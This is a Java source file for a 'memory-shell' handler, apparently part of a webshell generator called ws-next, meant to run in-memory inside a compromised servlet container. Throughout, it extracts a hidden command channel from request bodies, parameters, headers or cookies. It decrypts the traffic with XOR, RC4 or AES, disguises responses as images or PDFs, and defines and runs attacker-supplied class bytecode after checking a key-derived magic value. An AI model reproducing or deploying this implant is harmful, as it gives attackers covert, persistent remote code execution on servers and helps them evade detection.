package zq7kx;

/**
 * Standalone traffic-profile memory-shell handler loaded by generated Java
 * memory-shell injector templates. Implements equals(Object[]) as the request
 * entry point: the outer container template calls
 * runtime.equals(new Object[]{request, response}) after loading this class.
 *
 * Configuration is baked into the SPEC constant by the ws-next generator.
 */
public class WsMemshellHandler extends ClassLoader {

    private static final String SPEC = "__WSNEXT_MEMSPEC__";

    private static byte[] KEY_XOR = new byte[0];
    private static byte[] KEY_RC4 = new byte[0];
    private static byte[] KEY_AES128 = new byte[0];
    private static byte[] KEY_AES256 = new byte[0];
    private static byte[] KEY_AES256_IV = new byte[0];
    private static String BIND_KEY = "";
    private static byte[] FRAME_MAGIC = new byte[0];

    private String carrierKind = "raw";
    private String carrierName = "";
    private byte[] carrierPre = new byte[0];
    private byte[] carrierSuf = new byte[0];
    private int reqStripStart = 0;
    private int reqStripEnd = 0;
    private String[] reqSteps = new String[0];
    private String respChannel = "body";
    private String respName = "";
    private byte[] respPrefix = new byte[0];
    private byte[] respSuffix = new byte[0];
    private byte[] respWrapStart = new byte[0];
    private byte[] respWrapEnd = new byte[0];
    private String[] respSteps = new String[0];
    private String[][] respHeaders = new String[0][0];
    private String[][] respCookies = new String[0][0];
    private int respCode = 0;
    private boolean configured = false;

    private static volatile java.lang.reflect.Method RUNTIME_DISPATCH;

    public WsMemshellHandler() {
        super(Thread.currentThread().getContextClassLoader());
    }

    public Class<?> defineBytes(byte[] bytes) {
        return defineClass(null, bytes, 0, bytes.length);
    }

    public boolean equals(Object obj) {
        if (obj instanceof Object[] && ((Object[]) obj).length == 2) {
            Object[] pair = (Object[]) obj;
            try {
                ensureConfigured();
                return handle(pair[0], pair[1]);
            } catch (Throwable t) {
                return false;
            }
        }
        return this == obj;
    }

    public int hashCode() {
        return System.identityHashCode(this);
    }

    public String toString() {
        return "WsMemshellHandler";
    }

    private void ensureConfigured() {
        if (configured) {
            return;
        }
        synchronized (WsMemshellHandler.class) {
            if (!configured) {
                configureFromSpec(SPEC);
                configured = true;
            }
        }
    }

    private void configureFromSpec(String spec) {
        if (spec == null) {
            return;
        }
        String[] lines = spec.split("\n");
        for (int i = 0; i < lines.length; i++) {
            String line = lines[i];
            int eq = line.indexOf('=');
            if (eq <= 0) {
                continue;
            }
            String k = line.substring(0, eq);
            String v = line.substring(eq + 1);
            if ("carrierKind".equals(k)) {
                carrierKind = v;
            } else if ("carrierName".equals(k)) {
                carrierName = b64Text(v);
            } else if ("carrierPre".equals(k)) {
                carrierPre = b64Bytes(v);
            } else if ("carrierSuf".equals(k)) {
                carrierSuf = b64Bytes(v);
            } else if ("reqStripStart".equals(k)) {
                reqStripStart = parseIntSafe(v);
            } else if ("reqStripEnd".equals(k)) {
                reqStripEnd = parseIntSafe(v);
            } else if ("requestSteps".equals(k)) {
                reqSteps = splitSteps(v);
            } else if ("keyXor".equals(k)) {
                KEY_XOR = b64Bytes(v);
            } else if ("keyRc4".equals(k)) {
                KEY_RC4 = b64Bytes(v);
            } else if ("keyAes128".equals(k)) {
                KEY_AES128 = b64Bytes(v);
            } else if ("keyAes256".equals(k)) {
                KEY_AES256 = b64Bytes(v);
            } else if ("keyAes256Iv".equals(k)) {
                KEY_AES256_IV = b64Bytes(v);
            } else if ("bindKey".equals(k)) {
                BIND_KEY = b64Text(v);
            } else if ("responseChannel".equals(k)) {
                respChannel = v;
            } else if ("responseName".equals(k)) {
                respName = b64Text(v);
            } else if ("responsePrefix".equals(k)) {
                respPrefix = b64Bytes(v);
            } else if ("responseSuffix".equals(k)) {
                respSuffix = b64Bytes(v);
            } else if ("responseWrapStart".equals(k)) {
                respWrapStart = b64Bytes(v);
            } else if ("responseWrapEnd".equals(k)) {
                respWrapEnd = b64Bytes(v);
            } else if ("responseSteps".equals(k)) {
                respSteps = splitSteps(v);
            } else if ("headers".equals(k)) {
                respHeaders = splitPairs(v);
            } else if ("cookies".equals(k)) {
                respCookies = splitPairs(v);
            } else if ("responseCode".equals(k)) {
                respCode = parseIntSafe(v);
            }
        }
        FRAME_MAGIC = computeMagic(BIND_KEY);
    }

    private static int parseIntSafe(String s) {
        try {
            return Integer.parseInt(s.trim());
        } catch (Throwable ignore) {
            return 0;
        }
    }

    private static String[] splitSteps(String s) {
        if (s == null || s.length() == 0) {
            return new String[0];
        }
        String[] parts = s.split(",");
        java.util.ArrayList<String> out = new java.util.ArrayList<String>();
        for (int i = 0; i < parts.length; i++) {
            String p = parts[i].trim();
            if (p.length() > 0) {
                out.add(p);
            }
        }
        return out.toArray(new String[out.size()]);
    }

    private static String[][] splitPairs(String s) {
        if (s == null || s.length() == 0) {
            return new String[0][0];
        }
        String[] parts = s.split(";");
        java.util.ArrayList<String[]> out = new java.util.ArrayList<String[]>();
        for (int i = 0; i < parts.length; i++) {
            String p = parts[i];
            int c = p.indexOf(',');
            if (c > 0) {
                out.add(new String[] {b64Text(p.substring(0, c)), b64Text(p.substring(c + 1))});
            }
        }
        return out.toArray(new String[out.size()][]);
    }

    private static byte[] b64Bytes(String s) {
        if (s == null || s.length() == 0) {
            return new byte[0];
        }
        try {
            return base64Decode(s.getBytes("UTF-8"));
        } catch (Throwable ignore) {
            return new byte[0];
        }
    }

    private static String b64Text(String s) {
        if (s == null || s.length() == 0) {
            return "";
        }
        try {
            return new String(b64Bytes(s), "UTF-8");
        } catch (Throwable ignore) {
            return "";
        }
    }

    private static byte[] computeMagic(String key) {
        String k = key;
        if (k == null || k.length() == 0) {
            byte[] fb = new byte[] {45, 41, 52, 63, 34, 46, 119, 56, 51, 52, 62, 119, 49, 63, 35, 123};
            for (int i = 0; i < fb.length; i++) {
                fb[i] = (byte) (fb[i] ^ 0x5a);
            }
            try {
                k = new String(fb, "UTF-8");
            } catch (Throwable t) {
                k = new String(fb);
            }
        }
        byte[] bytes;
        try {
            bytes = k.getBytes("UTF-8");
        } catch (Throwable t) {
            bytes = k.getBytes();
        }
        int h = 0x811c9dc5;
        for (int i = 0; i < bytes.length; i++) {
            h ^= (bytes[i] & 0xff);
            h *= 16777619;
        }
        h ^= h >>> 16;
        if (h == 0) {
            h = 0x5A17C3E9;
        }
        return new byte[] {(byte) (h >>> 24), (byte) (h >>> 16), (byte) (h >>> 8), (byte) h};
    }

    private boolean handle(Object req, Object resp) throws Throwable {
        byte[] requestData = extractRequest(req);
        if (requestData == null || requestData.length == 0) {
            return false;
        }
        requestData = stripBetween(requestData, carrierPre, carrierSuf);
        requestData = stripAppends(requestData, reqStripStart, reqStripEnd);
        if (requestData == null || requestData.length == 0) {
            return false;
        }
        for (int i = 0; i < reqSteps.length; i++) {
            requestData = reqStep(reqSteps[i], requestData);
            if (requestData == null) {
                return false;
            }
        }
        byte[] responseData = dispatchFrame(requestData);
        if (responseData == null) {
            return false;
        }
        for (int i = 0; i < respSteps.length; i++) {
            responseData = respStep(respSteps[i], responseData);
            if (responseData == null) {
                return false;
            }
        }
        writeResponse(resp, responseData);
        return true;
    }

    private static boolean hasMagic(byte[] data, byte[] magic) {
        if (magic == null || magic.length != 4 || data == null || data.length < 8) {
            return false;
        }
        return (data[0] & 0xff) == (magic[0] & 0xff)
                && (data[1] & 0xff) == (magic[1] & 0xff)
                && (data[2] & 0xff) == (magic[2] & 0xff)
                && (data[3] & 0xff) == (magic[3] & 0xff);
    }

    private static byte[] maybeGunzip(byte[] b) throws Exception {
        if (b == null || b.length < 2 || (b[0] & 0xff) != 0x1f || (b[1] & 0xff) != 0x8b) {
            return b;
        }
        java.util.zip.GZIPInputStream gz = new java.util.zip.GZIPInputStream(
                new java.io.ByteArrayInputStream(b));
        java.io.ByteArrayOutputStream out = new java.io.ByteArrayOutputStream();
        byte[] buf = new byte[4096];
        int n;
        while ((n = gz.read(buf)) > 0) {
            out.write(buf, 0, n);
        }
        gz.close();
        return out.toByteArray();
    }

    private byte[] dispatchFrame(byte[] data) throws Throwable {
        if (data == null || data.length == 0) {
            return null;
        }
        if (hasMagic(data, FRAME_MAGIC)) {
            java.io.DataInputStream in = new java.io.DataInputStream(
                    new java.io.ByteArrayInputStream(data));
            in.readInt();
            int n = in.readInt();
            synchronized (WsMemshellHandler.class) {
                boolean fresh = RUNTIME_DISPATCH == null;
                for (int i = 0; i < n; i++) {
                    int nl = in.readInt();
                    if (nl < 0) {
                        return null;
                    }
                    byte[] nb = new byte[nl];
                    in.readFully(nb);
                    int codeLen = in.readInt();
                    if (codeLen < 0) {
                        return null;
                    }
                    byte[] cb = new byte[codeLen];
                    in.readFully(cb);
                    if (fresh) {
                        defineBytes(maybeGunzip(cb));
                    }
                }
                if (fresh) {
                    Class<?> wr = loadClass("zq7kx.WsRuntime");
                    RUNTIME_DISPATCH = wr.getMethod("dispatch", byte[].class);
                }
            }
            byte[] rest = new byte[in.available()];
            in.readFully(rest);
            data = rest;
        }
        java.lang.reflect.Method m = RUNTIME_DISPATCH;
        if (m == null || data == null || data.length == 0) {
            return null;
        }
        return (byte[]) m.invoke(null, new Object[] {data});
    }

    private byte[] extractRequest(Object req) throws Exception {
        if ("raw".equals(carrierKind)) {
            Object in = call(req, "getInputStream", null, null);
            if (in == null || !(in instanceof java.io.InputStream)) {
                return null;
            }
            return readAllBytes((java.io.InputStream) in);
        }
        if ("form".equals(carrierKind) || "url".equals(carrierKind)) {
            Object v = call(req, "getParameter", new Class[] {String.class}, new Object[] {carrierName});
            if (v == null) {
                return null;
            }
            return String.valueOf(v).getBytes("ISO-8859-1");
        }
        if ("query".equals(carrierKind)) {
            Object v = call(req, "getQueryString", null, null);
            if (v == null) {
                return null;
            }
            return percentDecodeBytes(String.valueOf(v).getBytes("ISO-8859-1"));
        }
        if ("header".equals(carrierKind)) {
            Object v = call(req, "getHeader", new Class[] {String.class}, new Object[] {carrierName});
            if (v == null) {
                return null;
            }
            return percentDecodeBytes(String.valueOf(v).getBytes("ISO-8859-1"));
        }
        if ("cookie".equals(carrierKind)) {
            Object cookies = call(req, "getCookies", null, null);
            if (cookies == null || !cookies.getClass().isArray()) {
                return null;
            }
            int n = java.lang.reflect.Array.getLength(cookies);
            for (int i = 0; i < n; i++) {
                Object c = java.lang.reflect.Array.get(cookies, i);
                Object nm = call(c, "getName", null, null);
                if (carrierName.equals(String.valueOf(nm))) {
                    Object val = call(c, "getValue", null, null);
                    if (val == null) {
                        return null;
                    }
                    return percentDecodeBytes(String.valueOf(val).getBytes("ISO-8859-1"));
                }
            }
            return null;
        }
        return null;
    }

    private void writeResponse(Object resp, byte[] data) throws Exception {
        if (data == null) {
            data = new byte[0];
        }
        byte[] out = new byte[respWrapStart.length + data.length + respWrapEnd.length];
        System.arraycopy(respWrapStart, 0, out, 0, respWrapStart.length);
        System.arraycopy(data, 0, out, respWrapStart.length, data.length);
        System.arraycopy(respWrapEnd, 0, out, respWrapStart.length + data.length, respWrapEnd.length);
        if (respCode != 0 && respCode != 200) {
            call(resp, "setStatus", new Class[] {Integer.TYPE}, new Object[] {Integer.valueOf(respCode)});
        }
        for (int i = 0; i < respHeaders.length; i++) {
            call(resp, "setHeader", new Class[] {String.class, String.class},
                    new Object[] {respHeaders[i][0], respHeaders[i][1]});
        }
        for (int i = 0; i < respCookies.length; i++) {
            call(resp, "addHeader", new Class[] {String.class, String.class},
                    new Object[] {"Set-Cookie", respCookies[i][0] + "=" + respCookies[i][1] + "; Path=/"});
        }
        if ("header".equals(respChannel)) {
            call(resp, "setHeader", new Class[] {String.class, String.class},
                    new Object[] {respName, new String(out, "ISO-8859-1")});
            call(resp, "setContentLength", new Class[] {Integer.TYPE}, new Object[] {Integer.valueOf(0)});
            return;
        }
        if ("cookie".equals(respChannel)) {
            call(resp, "addHeader", new Class[] {String.class, String.class},
                    new Object[] {"Set-Cookie", respName + "=" + percentEncodeBytes(out) + "; Path=/"});
            call(resp, "setContentLength", new Class[] {Integer.TYPE}, new Object[] {Integer.valueOf(0)});
            return;
        }
        Object ostream = call(resp, "getOutputStream", null, null);
        java.io.OutputStream os = (java.io.OutputStream) ostream;
        if (respPrefix.length > 0) {
            os.write(respPrefix);
        }
        os.write(out);
        if (respSuffix.length > 0) {
            os.write(respSuffix);
        }
        os.flush();
    }

    private static Object call(Object obj, String name, Class[] types, Object[] args) throws Exception {
        java.lang.reflect.Method m = findMethod(obj.getClass(), name, types);
        if (m == null) {
            throw new NoSuchMethodException(name);
        }
        try {
            m.setAccessible(true);
        } catch (Throwable ignore) {
        }
        return types == null ? m.invoke(obj) : m.invoke(obj, args);
    }

    private static java.lang.reflect.Method findMethod(Class<?> cls, String name, Class[] types) {
        Class<?>[] sig = types == null ? new Class[0] : types;
        for (Class<?> c = cls; c != null && c != Object.class; c = c.getSuperclass()) {
            try {
                return c.getDeclaredMethod(name, sig);
            } catch (Throwable ignore) {
            }
            Class<?>[] ifaces = c.getInterfaces();
            for (int i = 0; i < ifaces.length; i++) {
                try {
                    return ifaces[i].getMethod(name, sig);
                } catch (Throwable ignore) {
                }
            }
        }
        try {
            return cls.getMethod(name, sig);
        } catch (Throwable ignore) {
            return null;
        }
    }

    private static byte[] reqStep(String step, byte[] d) {
        if ("xor".equals(step)) return xor(d);
        if ("rc4".equals(step)) return rc4(d);
        if ("base64".equals(step)) return base64Decode(d);
        if ("hex".equals(step)) return unHex(d);
        if ("url".equals(step)) return urlDecode(d);
        if ("gzip".equals(step)) return gzipDecode(d);
        if ("json".equals(step)) return jsonDecode(d);
        if ("form".equals(step)) return formDecode(d);
        if ("datauri".equals(step)) return dataUriDecode(d);
        if ("xml".equals(step)) return xmlDecode(d);
        if ("aes128".equals(step)) return aes128(d, 2);
        if ("aes256".equals(step)) return aes256(d, 2);
        if ("pngidat".equals(step)) return pngIdatUnwrap(d);
        if ("gifdata".equals(step)) return gifDecode(d);
        if ("pdfstream".equals(step)) return pdfDecode(d);
        return d;
    }

    private static byte[] respStep(String step, byte[] d) {
        if ("xor".equals(step)) return xor(d);
        if ("rc4".equals(step)) return rc4(d);
        if ("base64".equals(step)) return base64Encode(d);
        if ("hex".equals(step)) return toHex(d);
        if ("url".equals(step)) return urlEncode(d);
        if ("gzip".equals(step)) return gzipEncode(d);
        if ("json".equals(step)) return jsonEncode(d);
        if ("form".equals(step)) return formEncode(d);
        if ("datauri".equals(step)) return dataUriEncode(d);
        if ("xml".equals(step)) return xmlEncode(d);
        if ("aes128".equals(step)) return aes128(d, 1);
        if ("aes256".equals(step)) return aes256(d, 1);
        if ("pngidat".equals(step)) return pngIdatChunk(d);
        if ("gifdata".equals(step)) return gifEncode(d);
        if ("pdfstream".equals(step)) return pdfEncode(d);
        return d;
    }

    private static String str(Object o) {
        return o == null ? "" : String.valueOf(o);
    }

    private static int intVal(Object o) {
        if (o == null) {
            return 0;
        }
        if (o instanceof Number) {
            return ((Number) o).intValue();
        }
        try {
            return Integer.parseInt(String.valueOf(o).trim());
        } catch (Throwable ignore) {
            return 0;
        }
    }

    private static byte[] decodeB64(Object o) {
        String s = str(o).trim();
        if (s.length() == 0) {
            return new byte[0];
        }
        return base64Decode(s.getBytes());
    }

    private static String[] strArray(Object o) {
        if (!(o instanceof java.util.List)) {
            return new String[0];
        }
        java.util.List<?> list = (java.util.List<?>) o;
        String[] out = new String[list.size()];
        for (int i = 0; i < out.length; i++) {
            out[i] = str(list.get(i));
        }
        return out;
    }

    private static String[][] pairs(Object o) {
        if (!(o instanceof java.util.List)) {
            return new String[0][0];
        }
        java.util.List<?> list = (java.util.List<?>) o;
        java.util.ArrayList<String[]> out = new java.util.ArrayList<String[]>();
        for (int i = 0; i < list.size(); i++) {
            Object item = list.get(i);
            if (item instanceof java.util.List) {
                java.util.List<?> kv = (java.util.List<?>) item;
                if (kv.size() >= 2) {
                    out.add(new String[] {str(kv.get(0)), str(kv.get(1))});
                }
            }
        }
        return out.toArray(new String[out.size()][]);
    }

    private static byte[] base64Decode(byte[] data) { if (data == null) { return null; } final String tbl = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"; java.io.ByteArrayOutputStream bos = new java.io.ByteArrayOutputStream(data.length); int acc = 0; int bits = 0; for (int i = 0; i < data.length; i++) { int c = data[i] & 0xff; if (c == '=') { break; } if (c == ' ' || c == '\r' || c == '\n' || c == '\t') { continue; } int v = tbl.indexOf((char) c); if (v < 0) { continue; } acc = (acc << 6) | v; bits += 6; if (bits >= 8) { bits -= 8; bos.write((acc >> bits) & 0xff); } } return bos.toByteArray(); }
    private static byte[] base64Encode(byte[] data) { if (data == null) { return new byte[0]; } final String tbl = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"; byte[] out = new byte[((data.length + 2) / 3) * 4]; int o = 0; for (int i = 0; i < data.length; i += 3) { int b0 = data[i] & 0xff; int b1 = i + 1 < data.length ? data[i + 1] & 0xff : 0; int b2 = i + 2 < data.length ? data[i + 2] & 0xff : 0; out[o++] = (byte) tbl.charAt(b0 >> 2); out[o++] = (byte) tbl.charAt(((b0 & 0x03) << 4) | (b1 >> 4)); out[o++] = (byte) (i + 1 < data.length ? tbl.charAt(((b1 & 0x0f) << 2) | (b2 >> 6)) : '='); out[o++] = (byte) (i + 2 < data.length ? tbl.charAt(b2 & 0x3f) : '='); } return out; }
    private static byte[] percentDecodeBytes(byte[] data) { java.io.ByteArrayOutputStream bos = new java.io.ByteArrayOutputStream(data.length); for (int i = 0; i < data.length; i++) { int b = data[i] & 0xff; if (b == '%' && i + 2 < data.length) { int hi = Character.digit((char) data[i + 1], 16); int lo = Character.digit((char) data[i + 2], 16); if (hi >= 0 && lo >= 0) { bos.write((hi << 4) | lo); i += 2; continue; } } bos.write(b); } return bos.toByteArray(); }
    private static String percentEncodeBytes(byte[] data) { StringBuilder sb = new StringBuilder(data.length * 2); for (int i = 0; i < data.length; i++) { int b = data[i] & 0xff; boolean keep = (b >= 'a' && b <= 'z') || (b >= 'A' && b <= 'Z') || (b >= '0' && b <= '9') || b == '-' || b == '_' || b == '.' || b == '~'; if (keep) { sb.append((char) b); } else { sb.append('%'); String h = Integer.toHexString(b).toUpperCase(); if (h.length() < 2) { sb.append('0'); } sb.append(h); } } return sb.toString(); }
    private static byte[] readAllBytes(java.io.InputStream in) throws java.io.IOException { java.io.ByteArrayOutputStream bos = new java.io.ByteArrayOutputStream(); byte[] buf = new byte[4096]; int n; while ((n = in.read(buf)) != -1) { if (n > 0) { bos.write(buf, 0, n); } } return bos.toByteArray(); }
    private static int indexOfBytes(byte[] haystack, byte[] needle, int from) { if (needle.length == 0) { return from <= haystack.length ? from : -1; } for (int i = Math.max(0, from); i <= haystack.length - needle.length; i++) { boolean ok = true; for (int j = 0; j < needle.length; j++) { if (haystack[i + j] != needle[j]) { ok = false; break; } } if (ok) { return i; } } return -1; }
    private static byte[] stripBetween(byte[] data, byte[] prefix, byte[] suffix) { int start = 0; if (prefix.length > 0) { int p = indexOfBytes(data, prefix, 0); if (p < 0) { return data; } start = p + prefix.length; } int end = data.length; if (suffix.length > 0) { int p = indexOfBytes(data, suffix, start); if (p >= 0) { end = p; } } if (end < start) { return new byte[0]; } byte[] out = new byte[end - start]; System.arraycopy(data, start, out, 0, out.length); return out; }
    private static byte[] stripAppends(byte[] data, int startLen, int endLen) { int total = startLen + endLen; if (total <= 0) { return data; } int n = data.length - total; if (n < 0) { return data; } byte[] out = new byte[n]; System.arraycopy(data, startLen, out, 0, n); return out; }
    private static String jsonEscape(String s) { StringBuilder sb = new StringBuilder(s.length() + 16); for (int i = 0; i < s.length(); i++) { char c = s.charAt(i); switch (c) { case '"': sb.append("\\\""); break; case '\\': sb.append("\\\\"); break; case '\b': sb.append("\\b"); break; case '\f': sb.append("\\f"); break; case '\n': sb.append("\\n"); break; case '\r': sb.append("\\r"); break; case '\t': sb.append("\\t"); break; default: if (c < 0x20) { sb.append(String.format("\\u%04x", Integer.valueOf(c))); } else { sb.append(c); } } } return sb.toString(); }
public static byte[] aes128(byte[] s, int mode){try{javax.crypto.Cipher c = javax.crypto.Cipher.getInstance("AES"); c.init(mode, new javax.crypto.spec.SecretKeySpec(KEY_AES128, "AES")); return c.doFinal(s);}catch(Exception e){return null;}}
public static byte[] aes256(byte[] s, int mode) { try { javax.crypto.Cipher c = javax.crypto.Cipher.getInstance("AES/CBC/PKCS5Padding"); javax.crypto.spec.IvParameterSpec ivParameterSpec =new javax.crypto.spec.IvParameterSpec(KEY_AES256_IV); c.init(mode, new javax.crypto.spec.SecretKeySpec(KEY_AES256,"AES"),ivParameterSpec); return c.doFinal(s); } catch (Exception e) { return null; } }
public static byte[] dataUriEncode(byte[] data){try{byte[] p="data:image/png;base64,".getBytes("UTF-8");byte[] out=new byte[p.length+data.length];System.arraycopy(p,0,out,0,p.length);System.arraycopy(data,0,out,p.length,data.length);return out;}catch(Exception e){return null;}}
public static byte[] dataUriDecode(byte[] data){try{String t=new String(data,"UTF-8");String p="data:image/png;base64,";if(t.startsWith(p)){return t.substring(p.length()).getBytes("UTF-8");}return data;}catch(Exception e){return null;}}
public static byte[] formEncode(byte[] data){try{String key=BIND_KEY;String text=new String(data,"UTF-8");return (percentEncodeBytes(key.getBytes("UTF-8"))+"="+percentEncodeBytes(text.getBytes("UTF-8"))).getBytes("UTF-8");}catch(Exception e){return null;}}
public static byte[] formDecode(byte[] data){try{String text=new String(data,"UTF-8").trim();int eq=text.indexOf('=');if(eq>=0){return new String(percentDecodeBytes(text.substring(eq+1).getBytes("UTF-8")),"UTF-8").getBytes("UTF-8");}return new String(percentDecodeBytes(text.getBytes("UTF-8")),"UTF-8").getBytes("UTF-8");}catch(Exception e){return null;}}
public static byte[] gifEncode(byte[] data){try{int len=Math.max(1,data.length);java.util.Random rnd=new java.util.Random();int w=Math.max(1,(int)Math.sqrt(len)+rnd.nextInt(3));int h=Math.max(1,(len+w-1)/w);byte[] ramp=new byte[256];for(int i=0;i<256;i++){ramp[i]=(byte)i;}java.awt.image.IndexColorModel icm=new java.awt.image.IndexColorModel(8,256,ramp,ramp,ramp);java.awt.image.BufferedImage img=new java.awt.image.BufferedImage(w,h,java.awt.image.BufferedImage.TYPE_BYTE_INDEXED,icm);byte[] raster=((java.awt.image.DataBufferByte)img.getRaster().getDataBuffer()).getData();System.arraycopy(data,0,raster,0,data.length);javax.imageio.ImageWriter wr=javax.imageio.ImageIO.getImageWritersByFormatName("gif").next();javax.imageio.ImageWriteParam p=wr.getDefaultWriteParam();javax.imageio.metadata.IIOMetadata meta=wr.getDefaultImageMetadata(new javax.imageio.ImageTypeSpecifier(img),p);org.w3c.dom.Node root=meta.getAsTree(meta.getNativeMetadataFormatName());for(int i=0;i<root.getChildNodes().getLength();i++){org.w3c.dom.Node n=root.getChildNodes().item(i);if("ImageDescriptor".equals(n.getNodeName())){((org.w3c.dom.Element)n).setAttribute("interlaceFlag","FALSE");}}meta.setFromTree(meta.getNativeMetadataFormatName(),root);java.io.ByteArrayOutputStream bos=new java.io.ByteArrayOutputStream();javax.imageio.stream.ImageOutputStream ios=javax.imageio.ImageIO.createImageOutputStream(bos);wr.setOutput(ios);wr.write(null,new javax.imageio.IIOImage(img,null,meta),p);ios.close();wr.dispose();return bos.toByteArray();}catch(Exception e){return null;}}
public static byte[] gifDecode(byte[] gif){try{java.awt.image.BufferedImage img=javax.imageio.ImageIO.read(new java.io.ByteArrayInputStream(gif));if(img==null){return null;}int w=img.getWidth();int h=img.getHeight();java.awt.image.IndexColorModel cml=(img.getColorModel() instanceof java.awt.image.IndexColorModel)?(java.awt.image.IndexColorModel)img.getColorModel():null;byte[] raw=new byte[w*h];int p=0;for(int y=0;y<h;y++){for(int x=0;x<w;x++){int idx=img.getRaster().getSample(x,y,0);raw[p++]=(byte)(cml!=null?cml.getRed(idx):idx);}}int end=raw.length;while(end>0&&raw[end-1]==0){end--;}byte[] out=new byte[end];System.arraycopy(raw,0,out,0,end);return out;}catch(Exception e){return null;}}
public static byte[] gzipEncode(byte[] data){try{java.io.ByteArrayOutputStream bos=new java.io.ByteArrayOutputStream();java.util.zip.GZIPOutputStream gz=new java.util.zip.GZIPOutputStream(bos);gz.write(data);gz.close();return bos.toByteArray();}catch(Exception e){return null;}}
public static byte[] gzipDecode(byte[] data){try{java.util.zip.GZIPInputStream gz=new java.util.zip.GZIPInputStream(new java.io.ByteArrayInputStream(data));java.io.ByteArrayOutputStream bos=new java.io.ByteArrayOutputStream();byte[] buf=new byte[4096];int n;while((n=gz.read(buf))!=-1){bos.write(buf,0,n);}gz.close();return bos.toByteArray();}catch(Exception e){return null;}}
public static byte[] toHex(byte[] data){final char[] h="0123456789abcdef".toCharArray();byte[] out=new byte[data.length*2];for(int i=0;i<data.length;i++){int v=data[i]&0xff;out[i*2]=(byte)h[v>>4];out[i*2+1]=(byte)h[v&15];}return out;}
public static byte[] unHex(byte[] data){java.io.ByteArrayOutputStream bos=new java.io.ByteArrayOutputStream();int hi=-1;for(int i=0;i<data.length;i++){int d=Character.digit((char)(data[i]&0xff),16);if(d<0){continue;}if(hi<0){hi=d;}else{bos.write((hi<<4)|d);hi=-1;}}return bos.toByteArray();}
public static byte[] jsonEncode(byte[] data){try{String key=BIND_KEY;String text=new String(data,"UTF-8");return ("{\""+jsonEscape(key)+"\":\""+jsonEscape(text)+"\"}").getBytes("UTF-8");}catch(Exception e){return null;}}
public static byte[] jsonDecode(byte[] data){try{String text=new String(data,"UTF-8");String key=BIND_KEY;String needle="\""+jsonEscape(key)+"\"";int p=text.indexOf(needle);if(p<0){return null;}p=text.indexOf(':',p+needle.length());if(p<0){return null;}int i=p+1;while(i<text.length()&&Character.isWhitespace(text.charAt(i))){i++;}if(i>=text.length()||text.charAt(i)!='\"'){return null;}i++;StringBuilder sb=new StringBuilder();while(i<text.length()){char c=text.charAt(i++);if(c=='\"'){return sb.toString().getBytes("UTF-8");}if(c=='\\'&&i<text.length()){char e=text.charAt(i++);switch(e){case 'n':sb.append('\n');break;case 'r':sb.append('\r');break;case 't':sb.append('\t');break;case 'b':sb.append('\b');break;case 'f':sb.append('\f');break;case 'u':sb.append((char)Integer.parseInt(text.substring(i,i+4),16));i+=4;break;default:sb.append(e);}}else{sb.append(c);}}return null;}catch(Exception e){return null;}}
public static byte[] pdfEncode(byte[] data){try{java.io.ByteArrayOutputStream bos=new java.io.ByteArrayOutputStream();java.util.zip.Deflater def=new java.util.zip.Deflater();def.setInput(data);def.finish();byte[] buf=new byte[1024];while(!def.finished()){bos.write(buf,0,def.deflate(buf));}def.end();byte[] z=bos.toByteArray();java.util.Random rnd=new java.util.Random();int w=64+rnd.nextInt(64);int h=Math.max(1,(data.length+w-1)/w);java.io.ByteArrayOutputStream out=new java.io.ByteArrayOutputStream();long[] offs=new long[6];out.write(("%PDF-1.4"+(char)10).getBytes("ISO-8859-1"));out.write(("%"+Integer.toHexString(rnd.nextInt())+(char)10).getBytes("ISO-8859-1"));offs[1]=out.size();out.write(("1 0 obj"+(char)10+"<< /Type /XObject /Subtype /Image /Width "+w+" /Height "+h+" /ColorSpace /DeviceGray /BitsPerComponent 8 /Filter /FlateDecode /Length "+z.length+" >>"+(char)10+"stream"+(char)10).getBytes("ISO-8859-1"));out.write(z);out.write(((char)10+"endstream"+(char)10+"endobj"+(char)10).getBytes("ISO-8859-1"));offs[2]=out.size();out.write(("2 0 obj"+(char)10+"<< /Type /Page /Parent 3 0 R /MediaBox [0 0 "+w+" "+h+"] /Resources << /XObject << /Im0 1 0 R >> >> /Contents 4 0 R >>"+(char)10+"endobj"+(char)10).getBytes("ISO-8859-1"));offs[3]=out.size();out.write(("3 0 obj"+(char)10+"<< /Type /Pages /Kids [2 0 R] /Count 1 >>"+(char)10+"endobj"+(char)10).getBytes("ISO-8859-1"));offs[4]=out.size();out.write(("4 0 obj"+(char)10+"<< /Length 0 >>"+(char)10+"stream"+(char)10+(char)10+"endstream"+(char)10+"endobj"+(char)10).getBytes("ISO-8859-1"));offs[5]=out.size();out.write(("5 0 obj"+(char)10+"<< /Type /Catalog /Pages 3 0 R >>"+(char)10+"endobj"+(char)10).getBytes("ISO-8859-1"));long xrefOff=out.size();out.write(("xref"+(char)10+"0 6"+(char)10+"0000000000 65535 f "+(char)10).getBytes("ISO-8859-1"));for(int i=1;i<=5;i++){out.write((String.format("%010d 00000 n ",offs[i])+(char)10).getBytes("ISO-8859-1"));}out.write(("trailer"+(char)10+"<< /Size 6 /Root 5 0 R >>"+(char)10+"startxref"+(char)10+xrefOff+(char)10+"%%EOF").getBytes("ISO-8859-1"));return out.toByteArray();}catch(Exception e){return null;}}
public static byte[] pdfDecode(byte[] pdf){try{String s=new String(pdf,0,Math.min(pdf.length,4194304),"ISO-8859-1");int p=s.indexOf("stream");while(p>=0){int start=p+6;if(start<s.length()&&s.charAt(start)==13){start++;}if(start<s.length()&&s.charAt(start)==10){start++;}int end=s.indexOf("endstream",start);if(end<0){return null;}byte[] z=new byte[end-start];System.arraycopy(pdf,start,z,0,z.length);if(z.length>2){java.io.ByteArrayOutputStream out=new java.io.ByteArrayOutputStream();java.util.zip.Inflater inf=new java.util.zip.Inflater();inf.setInput(z);byte[] buf=new byte[1024];while(!inf.finished()){out.write(buf,0,inf.inflate(buf));}inf.end();return out.toByteArray();}p=s.indexOf("stream",end);}return null;}catch(Exception e){return null;}}
